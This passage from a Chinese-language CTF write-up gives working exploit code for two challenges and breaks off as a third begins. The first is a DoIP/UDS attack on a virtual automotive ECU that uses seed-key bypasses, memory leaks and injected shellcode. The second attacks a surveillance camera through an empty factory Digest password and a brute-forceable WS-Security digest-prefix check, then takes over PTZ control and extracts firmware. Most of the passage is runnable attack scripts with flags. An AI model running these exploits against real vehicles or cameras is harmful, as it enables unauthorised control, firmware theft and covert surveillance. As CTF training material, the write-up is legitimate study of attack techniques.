    """Derive the hidden KWP-compatible 16-bit key recovered from the vECU."""
    if not 0 <= seed <= 0xFFFF:
        raise ValueError("legacy seed must fit in u16")
    value = seed
    value ^= (value << 7) & 0xFFFF
    value ^= value >> 9
    value ^= (value << 8) & 0xFFFF
    return ((0x9E37 * value) ^ 0x5A5A ^ 0x4B37) & 0xFFFF

def routine_key_from_seed(seed: bytes) -> bytes:
    """Derive the RID 0x0203 four-byte key from its three-byte seed."""
    if len(seed) != 3:
        raise ValueError("routine seed must be exactly three bytes")
    value = int.from_bytes(seed, "big")
    low = value & 0xFFFF
    rotated = ((low >> 3) | (low << 13)) & 0xFFFF
    mixed = (0x343FD * rotated + 0x269EC3) & 0xFFFFFFFF
    return (value ^ mixed).to_bytes(4, "big")

class SilGateClient:
    def __init__(
        self,
        host: str,
        port: int,
        *,
        tls: bool = True,
        timeout: float = 3.0,
        tester_address: int = DEFAULT_TESTER_ADDRESS,
        ecu_address: int = ECU_ADDRESS,
        cafile: Optional[str] = None,
    ):
        self.host = host
        self.port = port
        self.tls = tls
        self.timeout = timeout
        self.tester_address = tester_address
        self.ecu_address = ecu_address
        self.cafile = cafile
        self.sock: Optional[socket.socket] = None
        self._queued_diag: Deque[bytes] = deque()

    def __enter__(self) -> "SilGateClient":
        self.connect()
        return self

    def __exit__(self, exc_type, exc, tb) -> None:
        self.close()

    def connect(self) -> None:
        if self.sock is not None:
            raise SilGateError("client is already connected")
        raw = socket.create_connection((self.host, self.port), timeout=self.timeout)
        raw.settimeout(self.timeout)
        if self.tls:
            if self.cafile:
                context = ssl.create_default_context(cafile=self.cafile)
                wrapped = context.wrap_socket(raw, server_hostname=self.host)
            else:
                # CTF endpoints commonly use an ephemeral/self-signed certificate.
                context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
                wrapped = context.wrap_socket(raw, server_hostname=self.host)
            wrapped.settimeout(self.timeout)
            self.sock = wrapped
        else:
            self.sock = raw

    def close(self) -> None:
        if self.sock is not None:
            try:
                self.sock.close()
            finally:
                self.sock = None
                self._queued_diag.clear()

    def _socket(self) -> socket.socket:
        if self.sock is None:
            raise SilGateError("client is not connected")
        return self.sock

    def _recv_exact(self, size: int) -> bytes:
        chunks = bytearray()
        sock = self._socket()
        while len(chunks) < size:
            chunk = sock.recv(size - len(chunks))
            if not chunk:
                raise EOFError("peer closed the connection")
            chunks.extend(chunk)
        return bytes(chunks)

    def send_packet(
        self, payload_type: int, payload: bytes = b"", *, version: int = DOIP_VERSION
    ) -> None:
        if len(payload) > MAX_DOIP_PAYLOAD:
            raise ValueError("DoIP payload is unreasonably large")
        if version not in (0x02, DOIP_VERSION):
            raise ValueError("SilGate only accepts DoIP protocol versions 0x02/0x03")
        header = struct.pack(">BBHI", version, version ^ 0xFF, payload_type, len(payload))
        self._socket().sendall(header + payload)

    def recv_packet(self) -> DoIPPacket:
        header = self._recv_exact(8)
        version, inverse, payload_type, length = struct.unpack(">BBHI", header)
        if version not in (0x02, DOIP_VERSION) or inverse != (version ^ 0xFF):
            raise ProtocolError(
                f"invalid DoIP version pair 0x{version:02x}/0x{inverse:02x}"
            )
        if length > MAX_DOIP_PAYLOAD:
            raise ProtocolError(f"refusing oversized DoIP payload of {length} bytes")
        return DoIPPacket(payload_type, self._recv_exact(length))

    def vehicle_identification(self) -> VehicleAnnouncement:
        self.send_packet(PT_VEHICLE_IDENT_REQUEST)
        packet = self.recv_packet()
        if packet.payload_type != PT_VEHICLE_ANNOUNCEMENT:
            raise ProtocolError(
                f"expected vehicle announcement, got type 0x{packet.payload_type:04x}"
            )
        result = parse_vehicle_announcement(packet.payload)
        if result.logical_address != self.ecu_address:
            raise ProtocolError(
                f"unexpected ECU address 0x{result.logical_address:04x}"
            )
        return result

    def routing_activation(
        self,
        activation_type: int,
        credential: bytes = b"",
        *,
        declared_length: Optional[int] = None,
    ) -> RoutingActivationResponse:
        if declared_length is None:
            declared_length = len(credential)
        if not 0 <= declared_length <= 0xFF:
            raise ValueError("declared credential length must fit in u8")
        payload = struct.pack(">HBB", self.tester_address, activation_type, declared_length) + credential
        self.send_packet(PT_ROUTING_ACTIVATION_REQUEST, payload)
        packet = self.recv_packet()
        if packet.payload_type != PT_ROUTING_ACTIVATION_RESPONSE:
            raise ProtocolError(
                f"expected routing activation response, got type 0x{packet.payload_type:04x}"
            )
        if len(packet.payload) < 5:
            raise ProtocolError("short routing activation response")
        tester, ecu, result = struct.unpack(">HHB", packet.payload[:5])
        return RoutingActivationResponse(tester, ecu, result, packet.payload[5:])

    def _parse_diag_payload(self, payload: bytes) -> bytes:
        if len(payload) < 5:
            raise ProtocolError("short DoIP diagnostic payload")
        source, target = struct.unpack(">HH", payload[:4])
        if source != self.ecu_address or target != self.tester_address:
            raise ProtocolError(
                f"unexpected diagnostic route 0x{source:04x}->0x{target:04x}"
            )
        return payload[4:]

    def _recv_until_ack(self) -> None:
        while True:
            packet = self.recv_packet()
            if packet.payload_type == PT_DIAGNOSTIC_ACK:
                return
            if packet.payload_type == PT_DIAGNOSTIC_NACK:
                raise ProtocolError(f"DoIP diagnostic NACK: {packet.payload.hex()}")
            if packet.payload_type == PT_DIAGNOSTIC:
                self._queued_diag.append(self._parse_diag_payload(packet.payload))
                continue
            raise ProtocolError(
                f"unexpected DoIP packet while waiting for ACK: 0x{packet.payload_type:04x}"
            )

    def _send_diag_frame(self, frame: bytes) -> None:
        if not 1 <= len(frame) <= 8:
            raise ValueError("an ISO-TP frame must contain 1..8 bytes")
        payload = struct.pack(">HH", self.tester_address, self.ecu_address) + frame
        self.send_packet(PT_DIAGNOSTIC, payload)
        self._recv_until_ack()

    def _recv_diag_frame(self) -> bytes:
        if self._queued_diag:
            return self._queued_diag.popleft()
        while True:
            packet = self.recv_packet()
            if packet.payload_type == PT_DIAGNOSTIC:
                return self._parse_diag_payload(packet.payload)
            if packet.payload_type == PT_DIAGNOSTIC_ACK:
                continue
            if packet.payload_type == PT_DIAGNOSTIC_NACK:
                raise ProtocolError(f"DoIP diagnostic NACK: {packet.payload.hex()}")
            raise ProtocolError(
                f"unexpected DoIP packet while waiting for diagnostic data: 0x{packet.payload_type:04x}"
            )

    def send_isotp(self, data: bytes) -> None:
        if not data:
            raise ValueError("empty ISO-TP payload")
        if len(data) <= 7:
            self._send_diag_frame(bytes([len(data)]) + data + bytes(7 - len(data)))
            return

        if len(data) <= 0xFFF:
            first = bytes([0x10 | (len(data) >> 8), len(data) & 0xFF]) + data[:6]
            offset = 6
        elif len(data) <= 0xFFFFFFFF:
            first = b"\x10\x00" + struct.pack(">I", len(data)) + data[:2]
            offset = 2
        else:
            raise ValueError("ISO-TP payload is too large")
        self._send_diag_frame(first)

        sequence = 1
        while offset < len(data):
            fc = self._recv_diag_frame()
            if len(fc) < 3 or fc[0] >> 4 != 0x3:
                raise ProtocolError(f"expected ISO-TP flow control, received {fc.hex()}")
            flow_status = fc[0] & 0x0F
            if flow_status != 0:
                raise ProtocolError(f"unsupported ISO-TP flow status {flow_status}")
            block_size = fc[1]
            delay = parse_stmin(fc[2])
            frames_left = block_size if block_size else (len(data) - offset + 6) // 7
            last_send = time.monotonic()
            while offset < len(data) and frames_left:
                wait = delay - (time.monotonic() - last_send)
                if wait > 0:
                    time.sleep(wait)
                chunk = data[offset : offset + 7]
                frame = bytes([0x20 | sequence]) + chunk + bytes(7 - len(chunk))
                self._send_diag_frame(frame)
                last_send = time.monotonic()
                offset += len(chunk)
                sequence = (sequence + 1) & 0x0F
                frames_left -= 1

    def recv_isotp(self) -> bytes:
        first = self._recv_diag_frame()
        if not first:
            raise ProtocolError("empty ISO-TP frame")
        frame_type = first[0] >> 4
        if frame_type == 0:
            length = first[0] & 0x0F
            if length == 0 or length > 7 or len(first) < 1 + length:
                raise ProtocolError("invalid ISO-TP single frame length")
            return first[1 : 1 + length]
        if frame_type != 1 or len(first) < 2:
            raise ProtocolError(f"expected ISO-TP SF/FF, received {first.hex()}")

        if first[0] == 0x10 and first[1] == 0x00:
            if len(first) < 6:
                raise ProtocolError("short escaped ISO-TP first frame")
            total = int.from_bytes(first[2:6], "big")
            assembled = bytearray(first[6:])
        else:
            total = ((first[0] & 0x0F) << 8) | first[1]
            assembled = bytearray(first[2:])
        if total <= 7:
            raise ProtocolError("invalid ISO-TP first-frame length")

        # Ask the ECU to send the whole response without further block pauses.
        self._send_diag_frame(b"\x30\x00\x00" + bytes(5))
        expected_sequence = 1
        while len(assembled) < total:
            frame = self._recv_diag_frame()
            if not frame or frame[0] >> 4 != 0x2:
                raise ProtocolError(f"expected ISO-TP consecutive frame, received {frame.hex()}")
            if (frame[0] & 0x0F) != expected_sequence:
                raise ProtocolError(
                    f"ISO-TP sequence mismatch: expected {expected_sequence}, got {frame[0] & 0x0F}"
                )
            assembled.extend(frame[1:])
            expected_sequence = (expected_sequence + 1) & 0x0F
        return bytes(assembled[:total])

    def exchange_uds(self, request: bytes, *, allow_negative: bool = False) -> bytes:
        if not request:
            raise ValueError("empty UDS request")
        self.send_isotp(request)
        while True:
            response = self.recv_isotp()
            if len(response) >= 3 and response[0] == 0x7F:
                if response[2] == 0x78:  # response pending
                    continue
                if allow_negative:
                    return response
                raise NegativeResponse(response[1], response[2], response)
            return response

    def exchange_legacy(self, request: bytes, *, allow_negative: bool = False) -> bytes:
        """Use the hidden DoIP-v2 raw KWP compatibility channel."""
        if not request:
            raise ValueError("empty legacy request")
        payload = struct.pack(">HH", self.tester_address, self.ecu_address) + request
        self.send_packet(PT_DIAGNOSTIC, payload, version=0x02)
        self._recv_until_ack()
        response = self._recv_diag_frame()
        if len(response) >= 3 and response[0] == 0x7F and not allow_negative:
            raise NegativeResponse(response[1], response[2], response)
        return response

    def unlock_legacy(self) -> tuple[int, int]:
        response = self.exchange_legacy(b"\x27\x01")
        if len(response) != 4 or response[:2] != b"\x67\x01":
            raise ProtocolError(f"malformed legacy seed response: {response.hex()}")
        seed = int.from_bytes(response[2:4], "big")
        key = legacy_key_from_seed(seed)
        response = self.exchange_legacy(b"\x27\x02" + key.to_bytes(2, "big"))
        if response != b"\x67\x02":
            raise ProtocolError(f"legacy unlock failed: {response.hex()}")
        return seed, key

    def tester_present(self, suppress_response: bool = False) -> Optional[bytes]:
        sub = 0x80 if suppress_response else 0x00
        self.send_isotp(bytes([0x3E, sub]))
        return None if suppress_response else self.recv_isotp()

    def diagnostic_session(self, subfunction: int) -> bytes:
        return self.exchange_uds(bytes([0x10, subfunction]))

    def security_seed(self) -> bytes:
        response = self.exchange_uds(b"\x27\x11")
        if len(response) != 10 or response[:2] != b"\x67\x11":
            raise ProtocolError(f"malformed SecurityAccess seed response: {response.hex()}")
        return response[2:]

    def security_key(self, key: bytes) -> bytes:
        if len(key) != 4:
            raise ValueError("SecurityAccess key must be four bytes")
        return self.exchange_uds(b"\x27\x12" + key)

    def read_did(self, did: int) -> bytes:
        return self.exchange_uds(b"\x22" + struct.pack(">H", did))

    def write_did(self, did: int, data: bytes) -> bytes:
        return self.exchange_uds(b"\x2e" + struct.pack(">H", did) + data)

    def read_memory(self, address: int, size: int, *, absolute: bool = False) -> bytes:
        address_len = 8 if absolute else 4
        if not 0 <= address < (1 << (8 * address_len)):
            raise ValueError("address does not fit selected address format")
        if not 1 <= size <= 0x800:
            raise ValueError("read size must be 1..0x800")
        size_len = 1 if size <= 0xFF else 2
        fmt = (size_len << 4) | address_len
        request = (
            bytes([0x23, fmt])
            + address.to_bytes(address_len, "big")
            + size.to_bytes(size_len, "big")
        )
        response = self.exchange_uds(request)
        if not response or response[0] != 0x63:
            raise ProtocolError(f"malformed ReadMemory response: {response.hex()}")
        return response[1:]

    def routine_seed(self) -> bytes:
        response = self.exchange_uds(b"\x31\x04\x02\x03")
        if len(response) != 7 or response[:4] != b"\x71\x04\x02\x03":
            raise ProtocolError(f"malformed routine seed response: {response.hex()}")
        return response[4:]

    def routine_key(self, key: bytes) -> bytes:
        if len(key) != 4:
            raise ValueError("routine key must be four bytes")
        return self.exchange_uds(b"\x31\x05\x02\x03" + key)

    def unlock_routine(self) -> tuple[bytes, bytes]:
        seed = self.routine_seed()
        key = routine_key_from_seed(seed)
        response = self.routine_key(key)
        if response != b"\x71\x05\x02\x03\x00":
            raise ProtocolError(f"routine unlock failed: {response.hex()}")
        return seed, key

    def request_download(self, address: int, length: int) -> int:
        request = b"\x34\x00\x44" + struct.pack(">II", address, length)
        response = self.exchange_uds(request)
        if len(response) != 4 or response[:2] != b"\x74\x20":
            raise ProtocolError(f"malformed RequestDownload response: {response.hex()}")
        return int.from_bytes(response[2:4], "big")

    def request_upload(self, address: int, length: int) -> int:
        request = b"\x35\x00\x44" + struct.pack(">II", address, length)
        response = self.exchange_uds(request)
        if len(response) != 4 or response[:2] != b"\x75\x20":
            raise ProtocolError(f"malformed RequestUpload response: {response.hex()}")
        return int.from_bytes(response[2:4], "big")

    def transfer_download(self, blob: bytes, max_block_length: int) -> None:
        chunk_size = min(0xFFE, max_block_length - 2)
        if chunk_size <= 0:
            raise ProtocolError(f"invalid maxBlockLength {max_block_length}")
        counter = 1
        for offset in range(0, len(blob), chunk_size):
            response = self.exchange_uds(
                b"\x36" + bytes([counter]) + blob[offset : offset + chunk_size]
            )
            if response != b"\x76" + bytes([counter]):
                raise ProtocolError(f"malformed TransferData response: {response.hex()}")
            counter = (counter + 1) & 0xFF

    def request_transfer_exit(self) -> bytes:
        return self.exchange_uds(b"\x37")

    def transfer_upload(self, wanted: int) -> bytes:
        result = bytearray()
        counter = 1
        while len(result) < wanted:
            response = self.exchange_uds(b"\x36" + bytes([counter]))
            if len(response) < 2 or response[:2] != b"\x76" + bytes([counter]):
                raise ProtocolError(f"malformed upload TransferData response: {response.hex()}")
            chunk = response[2:]
            if not chunk:
                raise ProtocolError("upload ended before the requested length")
            result.extend(chunk)
            counter = (counter + 1) & 0xFF
        return bytes(result[:wanted])

    def download_routine(self, address: int, payload: bytes) -> bytes:
        blob = wrap_routine(payload)
        max_block_length = self.request_download(address, len(blob))
        self.transfer_download(blob, max_block_length)
        return self.request_transfer_exit()
```

利用入口：

```python
#!/usr/bin/env python3
"""End-to-end exploit for SilGate."""

from __future__ import annotations

import argparse
import time

from silgate import ProtocolError, SilGateClient, wrap_routine

OUTPUT_SIZE = 0xA0

# RDI is the restored legacy xorshift64 state. This position-independent code
# decrypts 0xa0 bytes in page two, measures the watchdog tick with RDTSC, and
# feeds the watchdog until RequestUpload safely terminates the routine thread.
PAYLOAD = bytes.fromhex(
    "488d1de9ffffff4889f8488db300100000b9140000004889c248c1e20d4831d0"
    "4889c248c1ea074831d04889c248c1e2114831d04831064883c608ffc975d74c"
    "8dabf81f0000440fb76306450fb77502f390664539750274f70f3148c1e22048"
    "09d04989c0450fb77502f390664539750274f70f3148c1e2204809d04989c14d"
    "29c166458965004d89ca49c1ea014d01ca4901c20f3148c1e2204809d04c39d0"
    "72f24489e089c266d1e883e201f7da81e208d0000031d0440fb7e06645896500"
    "4d01caebcf"
)

def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host")
    parser.add_argument("port", type=int)
    parser.add_argument("--plain", action="store_true")
    args = parser.parse_args()

    with SilGateClient(args.host, args.port, tls=not args.plain, timeout=5.0) as client:
        activation = client.routing_activation(1)
        if activation.result_code != 0x10:
            raise ProtocolError(f"production activation failed: {activation}")
        print("[+] zero-length production activation accepted")

        seed1, key1 = client.unlock_legacy()
        print(f"[+] legacy unlock #1: seed={seed1:04x} key={key1:04x}")

        response = client.diagnostic_session(0x02)
        if not response.startswith(b"\x50\x02"):
            raise ProtocolError(f"programming session failed: {response.hex()}")
        print("[+] programming session entered")

        # The 4-byte relative ReadMemory path is signed.  Its local stack buffer
        # starts at rsp+0x230, so -0x230 discloses the current ctx pointer.  The
        # per-connection MAP_32BIT routine mapping lives at ctx+0x54b0.
        state = int.from_bytes(client.read_memory(0xFFFFFDD0, 8), "little")
        routine_base = int.from_bytes(
            client.read_memory(state + 0x54B0, 8, absolute=True), "little"
        )
        if not state or not routine_base or routine_base & 0xFFF:
            raise ProtocolError(
                f"invalid pointer leak: state=0x{state:x} routine=0x{routine_base:x}"
            )
        print(f"[+] state=0x{state:x} routine_base=0x{routine_base:x}")
        connection_id = int.from_bytes(
            client.read_memory(state + 4, 4, absolute=True), "little"
        )
        watchdog_magic = connection_id & 0xFFFF
        if watchdog_magic == 0:
            watchdog_magic = 1
        watchdog_magic = (
            (watchdog_magic >> 1)
            ^ (0xD008 if watchdog_magic & 1 else 0)
        ) & 0xFFFF
        # wrap_routine serializes flags big-endian, while the payload reads the
        # ignored header field as a native little-endian watchdog value.
        header_flags = ((watchdog_magic & 0xFF) << 8) | (watchdog_magic >> 8)
        blob = wrap_routine(PAYLOAD, flags=header_flags)
        print(
            f"[+] connection_id={connection_id} "
            f"watchdog_magic=0x{watchdog_magic:04x}"
        )

        routine_seed, routine_key = client.unlock_routine()
        print(
            f"[+] routine handshake: seed={routine_seed.hex()} "
            f"key={routine_key.hex()}"
        )
        client.tester_present(suppress_response=True)

        max_block = client.request_download(routine_base, len(blob))
        print(f"[+] download opened: blob={len(blob)} maxBlockLength={max_block}")

        # Refresh the second-page ciphertext and its matching token after the
        # transfer has been opened, before writing the routine into page one.
        seed2, key2 = client.unlock_legacy()
        print(f"[+] legacy unlock #2: seed={seed2:04x} key={key2:04x}")
        client.tester_present(suppress_response=True)

        client.transfer_download(blob, max_block)
        client.tester_present(suppress_response=True)
        response = client.request_transfer_exit()
        if response != b"\x77":
            raise ProtocolError(f"routine launch failed: {response.hex()}")
        print("[+] routine accepted and launched")

        # Two watchdog ticks are deliberately observed by the payload before it
        # synchronizes.  Give it enough time to decrypt and enter its feed loop.
        time.sleep(0.10)
        client.request_upload(routine_base + 0x1000, OUTPUT_SIZE)
        recovered = client.transfer_upload(OUTPUT_SIZE)
        print(f"[+] recovered={recovered.hex()}")

    start = recovered.find(b"flag{")
    end = recovered.find(b"}", start + 5) if start >= 0 else -1
    if start < 0 or end < 0:
        raise SystemExit("[-] no complete flag marker in recovered plaintext")
    print(recovered[start : end + 1].decode("ascii"))

if __name__ == "__main__":
    main()
```

运行方式：

```
python -B exp.py HOST PORT
```

#### Flag

```
flag{q71gfIT8aR9tjr1qjrQaH8J0Sy6sb4PfQbGWU5IZ}
```

---

### 14. Smart Surveillance Camera - Remote PTZ Control

#### 服务与认证信息

附件说明设备把功能拆分到了多个认证域。本题需要使用两个服务：SSCP 控制服务负责 PTZ，私有 HTTP 媒体服务负责预览、诊断包和固件下载。

两份通信样本虽然遮掉了摘要值，但保留了后续利用所需的身份和算法参数：

- SSCP 用户名为 `camera_acc`，认证方式是 WS-Security UsernameToken；
- 媒体用户名为 `hub_primary_2`，认证方式是 SHA-256 HTTP Digest；
- Digest 的 `realm` 为 `TPC260`，`qop` 为 `auth`；
- 实时图片路径为 `/preview`。

#### 确定媒体账户的空口令

通信样本中的 `response` 已被遮掉，无法直接重放或从中反推密码。服务器会在第一次未认证请求中返回新的 `nonce`，因此可以用准确的账户名对候选口令进行在线验证。

`hub_primary_2` 是写入设备认证表的工厂服务身份。先测试零长度口令，即 `password = ""`。SHA-256 Digest 按下面的公式构造：

```
HA1 = SHA256(username + ":" + realm + ":" + password)
HA2 = SHA256(method + ":" + uri)
response = SHA256(HA1 + ":" + nonce + ":" + nc + ":" + cnonce + ":" + qop + ":" + HA2)
```

代入本题参数后，`HA1` 的原始输入为：

```
hub_primary_2:TPC260:
```

最后一个冒号后没有任何字符，这就是空口令。实际请求结果如下：

```
GET /preview
-> 401 Unauthorized
-> WWW-Authenticate: Digest realm="TPC260", qop="auth", algorithm=SHA-256, ...

GET /preview + Authorization: Digest ...
-> 200 OK
-> Content-Type: image/png
```

同一组凭据访问 `/diagnostic` 和 `/firmware/download` 也分别得到 ZIP 与固件二进制。服务端只有在完整 Digest 校验通过后才返回这些资源，因此 `200` 响应可以确定 `hub_primary_2` 的密码为空。

#### 诊断包与固件提取

解压 `/diagnostic` 返回的 ZIP，其中 `config.json` 给出了设备内部账户和初始姿态：

```json
{
  "camera_account_user": "camera_acc",
  "second_primary_user": "hub_primary_2",
  "pan_range": 172.5,
  "initial": {
    "pan": -150.0,
    "tilt": 10.0
  }
}
```

这同时确认了媒体通信样本中的账户和 SSCP 控制账户。

`/firmware/download` 返回自定义固件容器。前 8 字节是 `VSCPFW\x00\x01`，偏移 8 处的四字节小端整数是元数据长度，JSON 元数据从偏移 24 开始，元数据之后是 XZ 压缩数据：

```
0x00                 8 字节容器魔数
0x08                 uint32_le 元数据长度
0x18                 JSON 元数据
0x18 + metadata_len  XZ 压缩的 ELF
```

元数据中的关键字段为：

```json
{
  "model": "SSCP-CAM V1",
  "version": "1.0.3",
  "entry": "verify_username_token",
  "sha256": "b7068e50567a440c1bb60ba4ba7b55899bb587386e7f6a43f5b6a55bd6323fc6"
}
```

解压后得到 32 位小端 ARM ELF，计算出的 SHA-256 与元数据完全一致。

#### SSCP UsernameToken 漏洞

协议规定 PasswordDigest 的计算方式为：

```
Base64(SHA1(Base64Decode(Nonce) || Created || Password))
```

静态分析 `verify_username_token` 可以看到，它先检查四个字段非空并精确比较用户名，然后计算完整的预期摘要。问题出在最后一步：比较长度来自客户端提交的摘要，而不是预期摘要的固定长度。整理后的逻辑如下：

```c
int verify_username_token(
    const char *username,
    const char *nonce,
    const char *created,
    const char *supplied)
{
    char expected[64];

    if (!username || !nonce || !created || !supplied)
        return 0;
    if (!*username || !*nonce || !*created || !*supplied)
        return 0;
    if (strcmp(username, "camera_acc") != 0)
        return 0;
    if (make_password_digest(nonce, created, expected) < 0)
        return 0;

    return strncmp(expected, supplied, strlen(supplied)) == 0;
}
```

空摘要会被前面的非空检查拒绝，但一字符摘要可以进入 `strncmp`。预期摘要是 Base64 字符串，因此首字符只能来自下面 64 个字符：

```
ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/
```

客户端可以固定 `Nonce` 和 `Created`，依次提交这 64 个单字符摘要。错误字符返回认证失败，匹配预期摘要首字符的请求会通过认证并执行 SOAP Body。搜索上限只有 64 次，而且完全不需要恢复 SSCP 密码。枚举过程中不能改变 `Nonce` 或 `Created`，否则服务端计算出的预期摘要也会变化。

#### PTZ 控制与取图

利用成功后直接发送 `AbsoluteMove`。服务实际接受的坐标结构为 `Position/PanTilt`：

```markup
<tds:AbsoluteMove xmlns:tds="http://www.onvif.org/ver10/device/wsdl">
  <tptz:Position xmlns:tptz="http://www.onvif.org/ver20/ptz/wsdl"
                  xmlns:tt="http://www.onvif.org/ver10/schema">
    <tt:PanTilt x="120" y="0"/>
  </tptz:Position>
</tds:AbsoluteMove>
```

在 `-172.5 ~ 172.5` 的水平范围内分段移动并读取 `/preview`，可以定位到白板位于 `pan=120, tilt=0`。移动完成后再次使用 `hub_primary_2` 的空口令下载 `/preview`，即可取得白板图片。

#### Exp

运行示例：

```
python solve.py \
  --media-base http://n8ygktag.nestctf.cyberpeace.cn:58080 \
  --sscp-url http://luiminq3.nestctf.cyberpeace.cn:58080/sscp/device_service
```

完整脚本如下：

```python
#!/usr/bin/env python3
from __future__ import annotations

import argparse
import base64
import hashlib
import http.client
import io
import json
import lzma
import os
from pathlib import Path
import struct
import time
import zipfile
from urllib.parse import urlsplit
from urllib.request import parse_http_list, parse_keqv_list

MEDIA_USER = "hub_primary_2"
MEDIA_PASSWORD = ""
BASE64_ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"

def connection_for(parsed):
    if parsed.scheme != "http" or parsed.hostname is None:
        raise ValueError("only http:// targets are supported")
    return http.client.HTTPConnection(parsed.hostname, parsed.port or 80, timeout=12)

def digest_get(base_url: str, path: str, username: str, password: str) -> bytes:
    parsed = urlsplit(base_url)
    target = parsed.path.rstrip("/") + path
    conn = connection_for(parsed)
    try:
        conn.request("GET", target)
        first = conn.getresponse()
        first.read()
        challenge = first.getheader("WWW-Authenticate")
        if first.status != 401 or not challenge or not challenge.lower().startswith("digest "):
            raise RuntimeError(f"GET {target}: missing Digest challenge")

        params = parse_keqv_list(parse_http_list(challenge[7:]))
        algorithm = params.get("algorithm", "MD5")
        hash_name = algorithm.lower().replace("-", "")
        if hash_name not in {"md5", "sha256"}:
            raise RuntimeError(f"unsupported Digest algorithm: {algorithm}")

        def h(value: str) -> str:
            return hashlib.new(hash_name, value.encode()).hexdigest()

        qop = "auth"
        if qop not in [item.strip() for item in params.get("qop", "").split(",")]:
            raise RuntimeError("Digest challenge does not support qop=auth")
        nc = "00000001"
        cnonce = os.urandom(12).hex()
        ha1 = h(f"{username}:{params['realm']}:{password}")
        ha2 = h(f"GET:{target}")
        response = h(f"{ha1}:{params['nonce']}:{nc}:{cnonce}:{qop}:{ha2}")
        fields = [
            f'username="{username}"',
            f'realm="{params["realm"]}"',
            f'nonce="{params["nonce"]}"',
            f'uri="{target}"',
            f'response="{response}"',
            f"algorithm={algorithm}",
            f"qop={qop}",
            f"nc={nc}",
            f'cnonce="{cnonce}"',
        ]
        if "opaque" in params:
            fields.append(f'opaque="{params["opaque"]}"')

        conn.request(
            "GET",
            target,
            headers={"Authorization": "Digest " + ", ".join(fields)},
        )
        second = conn.getresponse()
        body = second.read()
        if second.status != 200:
            raise RuntimeError(f"authenticated GET {target}: HTTP {second.status}")
        return body
    finally:
        conn.close()

def soap_post(url: str, body: bytes) -> tuple[int, bytes]:
    parsed = urlsplit(url)
    conn = connection_for(parsed)
    try:
        conn.request(
            "POST",
            parsed.path or "/sscp/device_service",
            body=body,
            headers={"Content-Type": "application/soap+xml; charset=utf-8"},
        )
        response = conn.getresponse()
        return response.status, response.read()
    finally:
        conn.close()

def move_envelope(username: str, nonce: str, created: str, prefix: str, pan: float, tilt: float) -> bytes:
    return f'''<?xml version="1.0" encoding="UTF-8"?>
<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">
  <soap:Header>
    <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
      <wsse:UsernameToken>
        <wsse:Username>{username}</wsse:Username>
        <wsse:Password Type="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordDigest">{prefix}</wsse:Password>
        <wsse:Nonce EncodingType="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-soap-message-security-1.0#Base64Binary">{nonce}</wsse:Nonce>
        <wsu:Created xmlns:wsu="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd">{created}</wsu:Created>
      </wsse:UsernameToken>
    </wsse:Security>
  </soap:Header>
  <soap:Body>
    <tds:AbsoluteMove xmlns:tds="http://www.onvif.org/ver10/device/wsdl">
      <tptz:Position xmlns:tptz="http://www.onvif.org/ver20/ptz/wsdl"
                     xmlns:tt="http://www.onvif.org/ver10/schema">
        <tt:PanTilt x="{pan}" y="{tilt}"/>
      </tptz:Position>
    </tds:AbsoluteMove>
  </soap:Body>
</soap:Envelope>'''.encode()

def absolute_move(url: str, username: str, pan: float, tilt: float) -> str:
    nonce = base64.b64encode(os.urandom(16)).decode()
    created = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    for candidate in BASE64_ALPHABET:
        body = move_envelope(username, nonce, created, candidate, pan, tilt)
        status, response = soap_post(url, body)
        if status == 200 and b"AbsoluteMoveResponse" in response:
            return candidate
        if status not in {400, 401, 403}:
            raise RuntimeError(f"unexpected SSCP response: HTTP {status}")
    raise RuntimeError("no one-character PasswordDigest prefix was accepted")

def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--media-base", required=True, help="for example http://host:58080")
    parser.add_argument("--sscp-url", required=True, help="full /sscp/device_service URL")
    parser.add_argument("--pan", type=float, default=120.0)
    parser.add_argument("--tilt", type=float, default=0.0)
    parser.add_argument("--output", type=Path, default=Path("solve_output"))
    args = parser.parse_args()
    args.output.mkdir(parents=True, exist_ok=True)

    diagnostic = digest_get(args.media_base, "/diagnostic", MEDIA_USER, MEDIA_PASSWORD)
    (args.output / "diagnostic.zip").write_bytes(diagnostic)
    with zipfile.ZipFile(io.BytesIO(diagnostic)) as archive:
        config = json.loads(archive.read("config.json"))
    camera_user = config["camera_account_user"]

    firmware = digest_get(args.media_base, "/firmware/download", MEDIA_USER, MEDIA_PASSWORD)
    (args.output / "firmware.bin").write_bytes(firmware)
    if firmware[:8] != b"VSCPFW\x00\x01":
        raise RuntimeError("unexpected firmware container magic")
    metadata_length = struct.unpack_from("<I", firmware, 8)[0]
    metadata_end = 24 + metadata_length
    metadata = json.loads(firmware[24:metadata_end])
    elf = lzma.decompress(firmware[metadata_end:])
    if hashlib.sha256(elf).hexdigest() != metadata["sha256"]:
        raise RuntimeError("firmware payload SHA-256 mismatch")
    (args.output / "vscp_dev.elf").write_bytes(elf)

    prefix = absolute_move(args.sscp_url, camera_user, args.pan, args.tilt)
    print(f"accepted PasswordDigest prefix: {prefix}")
    time.sleep(0.5)

    preview = digest_get(args.media_base, "/preview", MEDIA_USER, MEDIA_PASSWORD)
    image_path = args.output / "flag.png"
    image_path.write_bytes(preview)
    print(f"saved {image_path}")

if __name__ == "__main__":
    main()
```

#### Flag

```
flag{a99b94028914616a52ee3710af475836}
```

---

### 15. Pending Review

#### 题目分析

程序是一个自带 HTTP 服务的 x86-64 ELF。保护为 PIE、NX、栈保护和 Full RELRO，附带的 seccomp 规则禁止 `execve`、`execveat`、`sendfile` 等调用，但允许 `open/openat`、`read` 和 `write`，因此最终使用 ORW 读取 flag。

